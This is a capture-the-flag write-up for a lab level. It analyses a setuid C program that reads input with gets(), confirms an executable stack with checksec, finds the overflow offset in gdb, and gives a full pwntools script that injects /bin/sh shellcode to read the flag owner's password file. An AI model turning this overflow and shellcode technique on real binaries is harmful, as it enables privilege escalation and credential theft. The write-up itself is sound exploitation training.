Inside this level we have a file case.c and the executable case

```bash
$ ls -l
total 24
-rwsr-x--- 1 flag00  level00 16792 Jun  9  2026 case
-r--r--r-- 1 level00 level00  2416 Jun  9  2026 case.c
-r--r--r-- 1 level00 level00    77 Jun  9  2026 README
```

When we look at the file

```c
static void auth_loop(void) {
    char credentials[64];
    int sid = create_session();

    if (sid < 0) {
        fprintf(stderr, "[-] Session limit reached\n");
        exit(1);
    }

    printf("[SPRAWL//NET] Session %d initialized\n", sid);
    printf("[SPRAWL//NET] Enter credentials: ");
    fflush(stdout);

    gets(credentials);

    log_attempt(credentials, verify_credentials(credentials));

    if (verify_credentials(credentials)) {
        printf("[SPRAWL//NET] Access granted. Token: %s\n",
            sessions[sid].token);
    } else {
        printf("[SPRAWL//NET] Access denied.\n");
        printf("[SPRAWL//NET] Audit: %s\n", audit_log);
    }
}
```

We see that the call to gets is dangerous because it doesn't stop at n character. Maybe we can find a way to overflow and find a way to execute some code on the stack but we need to check if is possible using checksec 

```bash
$ checksec case
[*] '/home/level00/case'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

Good news the stack is exectuble so we will find the correct offset to execute some shellcode to run bash and cat the flag because case executable is from user flag00. To find the correct offset we will use the cyclic pattern generator from wiremask longer than 2048 to be sure we overflow.

```bash
$ gdb -n ./case

  ╔══════════════════════════════════════╗
  ║   SPRAWL//NET Authentication v2.1   ║
  ║      Console cowboy detected.        ║
  ╚══════════════════════════════════════╝

[SPRAWL//NET] Session 0 initialized
[SPRAWL//NET] Enter credentials: Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0B
[SPRAWL//NET] Access denied.
[SPRAWL//NET] Audit: [1797473992] user=Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3A

Program received signal SIGSEGV, Segmentation fault.
(gdb) info registers rbp
rbp            0x4138634137634136  0x4138634137634136
```

And inside wiremask website we see the offset is 80 at rbp. But we also need the correct adress of the buffer so inside gdb we break at some point to get the adress of credentials

```bash
(gdb) disas auth_loop
   0x000000000040158f <+131>:	lea    -0x50(%rbp),%rax
   0x0000000000401593 <+135>:	mov    %rax,%rdi
(gdb) break *0x0000000000401593
Breakpoint 1 at 0x401593
(gdb) run
 ...
(gdb) info registers rbp
rbp            0x7fffffffecb0      0x7fffffffecb0
```

So we came up with this python script to generate a payload.

```python
import struct
import sys

from pwn import asm, context, shellcraft

context.arch = "amd64"
context.os = "linux"

BUF      = 0x7fffffffecb0
OFFSET   = 88
RET      = BUF + OFFSET + 8

shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-p"], 0))

payload  = b"A" * OFFSET
payload += struct.pack("<Q", RET)
payload += shellcode
payload += b"\n"

sys.stdout.buffer.write(payload)
```

And we execute the bash command

```bash
$ (python3 exploit.py ; cat) | env -i ./case

  ╔══════════════════════════════════════╗
  ║   SPRAWL//NET Authentication v2.1   ║
  ║      Console cowboy detected.        ║
  ╚══════════════════════════════════════╝

[SPRAWL//NET] Session 0 initialized
[SPRAWL//NET] Enter credentials: [SPRAWL//NET] Access denied.
[SPRAWL//NET] Audit: [1797475125] user=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA���� status=FAIL
cat /home/flag00/.pass
czugaihitjx0lys47blkh0qwtzz1c9g6
```

